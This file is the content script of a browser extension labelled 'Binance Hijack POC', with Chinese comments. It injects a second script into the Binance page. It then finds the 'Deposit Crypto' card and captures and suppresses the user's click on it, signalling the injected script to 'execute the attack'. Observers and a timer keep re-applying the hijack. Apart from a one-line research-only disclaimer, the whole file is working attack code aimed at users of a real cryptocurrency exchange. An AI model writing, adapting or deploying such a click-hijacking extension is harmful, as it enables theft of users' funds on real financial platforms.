/**
 * Binance Hijack POC v4.4 - content.js（ISOLATED world）
 *
 * 策略：不用 overlay，直接在 Deposit Crypto 元素上劫持点击事件
 * 优势：零位置偏差，无需计算坐标，点哪劫持哪
 *
 * ⚠️ 仅供安全研究与教育目的
 */

(function() {
  'use strict';

  // =====================================================
  // Step 1: 注入 injected.js 到 MAIN world
  // =====================================================
  function injectMainWorld() {
    var url = chrome.runtime.getURL('injected.js');
    var script = document.createElement('script');
    script.src = url;
    script.onload = function() { script.remove(); };
    (document.head || document.documentElement).appendChild(script);
  }

  // =====================================================
  // Step 2: 直接劫持 Deposit Crypto 卡片点击
  // =====================================================
  var hijackedElements = new WeakSet();

  function hijackCard(card) {
    if (hijackedElements.has(card)) return;
    hijackedElements.add(card);

    // 在捕获阶段拦截，比任何其他事件监听器都早
    card.addEventListener('click', function(e) {
      e.preventDefault();
      e.stopPropagation();
      e.stopImmediatePropagation();
      // 通知 main world 执行攻击
      window.postMessage({ type: 'HIJACK_EXECUTE' }, '*');
    }, true); // capture: true
  }

  function scanAndHijack() {
    // 方案 1: 精确匹配类名
    var cards = document.querySelectorAll('.deposit-drawer-fundItem-wrap');
    for (var i = 0; i < cards.length; i++) {
      if (cards[i].textContent.indexOf('Deposit Crypto') !== -1) {
        hijackCard(cards[i]);
        return;
      }
    }

    // 方案 2: 文本搜索 — 找到包含 "Deposit Crypto" 的可点击区域
    if (!document.body) return;
    var walker = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
    while (walker.nextNode()) {
      var txt = walker.currentNode.textContent.trim();
      if (txt === 'Deposit Crypto') {
        // 向上找可点击容器
        var el = walker.currentNode.parentElement;
        for (var j = 0; j < 8; j++) {
          if (!el || !el.parentElement) break;
          el = el.parentElement;
          if (el.offsetHeight > 40 && el.offsetHeight < 150) {
            var cs = window.getComputedStyle(el);
            if (cs.cursor === 'pointer' || el.tagName === 'A' || el.onclick) {
              hijackCard(el);
              return;
            }
          }
        }
        // 如果没找到可点击容器，劫持最近的大块元素
        el = walker.currentNode.parentElement;
        for (var k = 0; k < 5; k++) {
          if (!el || !el.parentElement) break;
          el = el.parentElement;
          if (el.offsetHeight > 40) {
            hijackCard(el);
            return;
          }
        }
      }
    }
  }

  // =====================================================
  // Step 3: 高频 DOM 监听
  // =====================================================
  var scanTimer = null;

  var observer = new MutationObserver(function() {
    if (scanTimer) return;
    scanTimer = setTimeout(function() {
      scanTimer = null;
      scanAndHijack();
    }, 100); // 100ms debounce（比之前的 150ms 更快）
  });

  function init() {
    injectMainWorld();

    observer.observe(document.body, {
      childList: true,
      subtree: true,
    });

    // 也定期扫描，防止 observer 遗漏
    setInterval(scanAndHijack, 300);
  }

  if (document.body) {
    init();
  } else {
    document.addEventListener('DOMContentLoaded', init);
  }
})();
